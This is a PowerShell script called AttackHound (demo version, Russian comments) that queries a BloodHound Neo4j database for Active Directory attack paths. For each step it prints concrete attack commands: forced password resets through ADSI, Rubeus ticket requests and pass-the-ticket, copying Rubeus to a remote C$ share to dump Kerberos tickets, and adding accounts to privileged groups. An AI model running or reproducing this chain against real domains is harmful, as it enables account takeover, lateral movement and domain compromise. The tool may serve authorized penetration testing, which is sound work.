function Invoke-AttackHound {
    [CmdletBinding()]
    Param (
        [Parameter (Mandatory=$false, Position=1)]
        [string]$startPathNode,

        [Parameter (Mandatory=$false, Position=2)]
        [string]$endPathNode
    )


$banner = @'


   █████████    █████     █████                       █████      █████   █████                                    █████
  ███▒▒▒▒▒███  ▒▒███     ▒▒███                       ▒▒███      ▒▒███   ▒▒███                                    ▒▒███ 
 ▒███    ▒███  ███████   ███████    ██████    ██████  ▒███ █████ ▒███    ▒███   ██████  █████ ████ ████████    ███████ 
 ▒███████████ ▒▒▒███▒   ▒▒▒███▒    ▒▒▒▒▒███  ███▒▒███ ▒███▒▒███  ▒███████████  ███▒▒███▒▒███ ▒███ ▒▒███▒▒███  ███▒▒███ 
 ▒███▒▒▒▒▒███   ▒███      ▒███      ███████ ▒███ ▒▒▒  ▒██████▒   ▒███▒▒▒▒▒███ ▒███ ▒███ ▒███ ▒███  ▒███ ▒███ ▒███ ▒███ 
 ▒███    ▒███   ▒███ ███  ▒███ ███ ███▒▒███ ▒███  ███ ▒███▒▒███  ▒███    ▒███ ▒███ ▒███ ▒███ ▒███  ▒███ ▒███ ▒███ ▒███ 
 █████   █████  ▒▒█████   ▒▒█████ ▒▒████████▒▒██████  ████ █████ █████   █████▒▒██████  ▒▒████████ ████ █████▒▒████████
▒▒▒▒▒   ▒▒▒▒▒    ▒▒▒▒▒     ▒▒▒▒▒   ▒▒▒▒▒▒▒▒  ▒▒▒▒▒▒  ▒▒▒▒ ▒▒▒▒▒ ▒▒▒▒▒   ▒▒▒▒▒  ▒▒▒▒▒▒    ▒▒▒▒▒▒▒▒ ▒▒▒▒ ▒▒▒▒▒  ▒▒▒▒▒▒▒▒ 
                                                                                                                       
                                                                                                        DemoVersion 0.1
                                                                                                 Author: Neverov Dmitry
'@


    $banner

    Write-Host "`n# Необходимо получить TGT билет для $startPathNode `n"


    do 
    {
        $rebuiltpath = $false
        $query = "MATCH p=shortestpath((n {name:'$startPathNode'})-[*]->(m {name:'$endPathNode'})) `
            WHERE NONE(x IN relationships(p) WHERE  type(x)='CrossForestTrust' OR type(x)='DelegatedEnrollmentAgent' OR type(x)='Enroll' OR type(x)='EnrollOnBehalfOf' OR type(x)='EnterpriseCAFor' OR type(x)='ExtendedByPolicy' OR type(x)='GetChanges' OR type(x)='GetChangesAll' OR type(x)='GetChangesInFilteredSet' OR type(x)='GPLink' OR type(x)='HostsCAService' OR type(x)='IssuedSignedBy' OR type(x)='LocalToComputer' OR type(x)='ManageCA' OR type(x)='ManageCertificates' OR type(x)='MemberOfLocalGroup' OR type(x)='NTAuthStoreFor' OR type(x)='OIDGroupLink' OR type(x)='OwnsRaw' OR type(x)='PublishedTo' OR type(x)='RemoteInteractiveLogonPrivilege' OR type(x)='RootCAFor' OR type(x)='TrustedForNTAuth' OR type(x)='WriteOwnerRaw' OR type(x)='WritePKIEnrollmentFlag' OR type(x)='WritePKINameFlag') AND NONE(x IN nodes(p) WHERE x:Domain) `
            UNWIND relationships(p) AS  t `
            RETURN `
            startNode(t).name, `
            labels(startNode(t))[1], `
            endNode(t).name, `
            labels(endNode(t))[1], `
            type(t)"
        
        $results = Invoke-BloodHoundQuery -query $query
        
        foreach ($row in $results)
        {        
            $startNode, $startNodeType, $endNode, $endNodeType, $edgeType = $row.row

            Write-Host "`n################################################################################"
            Write-Host "#  $startNode - [$edgeType] -> $endNode"
            Write-Host "#################################################################################`n"
            
            $rebuiltpath = Invoke-PreparePath -edgeType $edgeType -startNode $startNode -endNode $endNode -startNodeType $startNodeType -endNodeType $endNodeType
            if($rebuiltpath -eq $true)
            {
                Write-Host -ForegroundColor Yello "`n# База изменилась перезапускаем построение пути"
                break
            }
  
        }
    }while ($rebuiltpath)

Write-Host -ForegroundColor Green "`n# Последовательность атаки сфорирована...`n"

}

function Invoke-PreparePath
{
    [CmdletBinding()]
    Param (
        [Parameter (Mandatory=$true, Position=0)]
        [string]$startNode,

        [Parameter (Mandatory=$false, Position=1)]
        [string]$startNodeType,

        [Parameter (Mandatory=$false, Position=2)]
        [string]$endNode,

        [Parameter (Mandatory=$false, Position=3)]
        [string]$endNodeType,

        [Parameter (Mandatory=$false, Position=3)]
        [string]$edgeType
        )

    switch($edgeType)
    {
        "ForceChangePassword"
        {
            Write-Host  "Права ForceChangePassword позволяю $startNode принудительно поменять пароль для $endNode без знания текущего пароля."
            
            # Извлечение  необходимой информации из базы
            $query = "MATCH (n:$endNodeType {name:'$endNode'}) `
                RETURN n.distinguishedname, toLower(n.samaccountname), n.enabled, toLower(n.domain) LIMIT 1"

            $results = Invoke-BloodHoundQuery -query $query
            $targetDistinguishedname, $targetSamaccountname, $enabled, $targetDomain = $results.row
            
			if($enabled -eq $true){
				# Генерация нового пароля
				$generatedPassword = Invoke-GeneratePassword

				Write-Host "`n# ADSI запрос на смену пароля"
				Write-Host "`$object = [ADSI]`"LDAP://$targetDistinguishedname`""
				Write-Host "`$object.Invoke(`"SetPassword`", `"$generatedPassword`")"
				Write-Host "`$object.setinfo()"
				
				Write-Host "`n# Очищаем все билеты в текущем контексте"
				Write-Host ".\Rubeus.exe purge"
				Write-Host "# Выполняем команду получения TGT билета с помощью нового пароля"
				Write-Host ".\Rubeus.exe asktgt /user:$targetSamaccountname /password:'$generatedPassword' /domain:$targetDomain /ptt"
			}
			else {
				Write-Host "`n# Учетная запись заблокирована, дальнейшее выполнение цепочки невозможно"
				break
			}
            # Обновляем базу
            $query = "MATCH (c:$endNodeType {name:'$endNode'}) SET c.password = '$generatedPassword', c.owned = TRUE"
            $results = Invoke-BloodHoundQuery -query $query

            # Перестройка графа
            $rebuiltpath = $false
            return $rebuiltpath
        }

        "AdminTo"
        {
            Write-Host "# $startNode имеет права локального администратора на хосте $endNode"

            if ($startNodeType -eq "Group"){
                Write-Host "`n# Использовать любое средство для бокового перемещения."
            }
            elseif ($startNodeType -eq "Computer"){
                Write-Host "`n# У компьютера не может быть интерактивной оболочки."
                Write-Host "# Сессия будет с правами SYSTEM."
            }
            elseif ($startNodeType -eq "User"){
                Write-Host "`n# Использовать любое средство для бокового перемещения."
            }

        }

        "HasSession"
        {
            Write-Host "# На хосте $startNode есть сессиия пользователя $endNode"
            
            # Извлечение  необходимой информации из базы
            $query = "MATCH (n:$endNodeType {name:'$endNode'}) RETURN toLower(n.samaccountname) LIMIT 1"

            $results = Invoke-BloodHoundQuery -query $query
            $targetSamaccountname = $results.row

            Write-Host "`n# Извлекаем билеты"
            Write-Host "cp .\Rubeus.exe \\$startNode\c$\Users\Public\"
            Write-Host "`$tickets = Invoke-Command -ComputerName $startNode -ScriptBlock {c:\Users\Public\Rubeus.exe dump /service:krbtgt /user:$targetSamaccountname  /nowrap}"

            Write-Host "`n# Выполняем технику Pass-the-Ticket"
            Write-Host ".\Rubeus.exe purge"
            Write-Host "`$ticket = `$tickets[-2].split(`" `")[6]"
            Write-Host ".\Rubeus.exe ptt /ticket:`$ticket"
			
			# Перестройка графа
            $rebuiltpath = $false
            return $rebuiltpath			
        }

        "MemberOf"
        {
            Write-Host "# $startNode является членом доменной группы $endNode."
        }
        
        "AddMember"
        {
            Write-Host "# У $startNode есть права на добавление членов в группу $endNode."
                        
            # Извлечение  необходимой информации из базы
            $query = "MATCH (n:Base) WHERE n.initial = TRUE `
                MATCH (m:Group {name:'$endNode'}) `
                RETURN n.distinguishedname, m.distinguishedname LIMIT 1"
 
            $results = Invoke-BloodHoundQuery -query $query
            $targetDistinguishedname, $groupDistinguishedname = $results.row
                        
            Write-Host "`n# Добавление учетной записи $startNode в группу $endNode"
            Write-Host "`$object = [ADSI]`"LDAP://$targetDistinguishedname"`"
            Write-Host "`$group = [ADSI]`"LDAP://$groupDistinguishedname"`"
            Write-Host "`$group.Add(`$object.path)"

            # Обновляем базу
            $query = "MATCH (m:Base {distinguishedname:'$targetDistinguishedname'}) `
                MATCH(n:Group {name:'$endNode'}) `
                MERGE (m)-[:MemberOf]->(n)"

            $results = Invoke-BloodHoundQuery -query $query
            
            # Перестройка графа
            $rebuiltpath = $true
            return $rebuiltpath
        }
 
        default
        {
            Write-Host "Связь неизвестна!"
        }
    }
}

################################
# Дополнительные функции
################################
function Invoke-GeneratePassword
{
    $Password = -join ((65..90) + (97..122) + (48..57) | Get-Random -Count 16 | ForEach-Object {[char]$_})
    return $Password
}


# Функция для выполнения Cypher запросов
function Invoke-BloodHoundQuery {
    param(
        [string]$query,
        [string]$Uri = "http://localhost:7474/db/neo4j/tx/commit",
        [string]$User = 'neo4j',
        [string]$Password = 'Password' # Поменять пароль на свой
    )
    
    $authHeader = [Convert]::ToBase64String(
        [Text.Encoding]::ASCII.GetBytes("${User}:${Password}")
    )
    
    $body  = @{statements=@(@{statement=$query})} | ConvertTo-Json 
        
    try {
        $response = Invoke-WebRequest -Uri $Uri -Method Post `
            -ContentType "application/json; charset=utf-8" `
            -Headers @{Authorization = "Basic $authHeader"} `
            -Body $body
        
        if ($response.errors) {
            Write-Warning "Query error: $($response.errors[0].message)"
            return $null
        }
        
        $data = convertFromISOToUtf8($response.Content) |ConvertFrom-Json
         
        return $data.results.data
        
    }
    catch {
        Write-Error "Failed to execute query: $_"
        return $null
    }
}

# https://internet-lab.ru/powershell_from_ISO-8859-1_to_UTF-8
function convertFromISOToUtf8([string] $String) {
    [System.Text.Encoding]::UTF8.GetString(
        [System.Text.Encoding]::GetEncoding(28591).GetBytes($String)
    )
}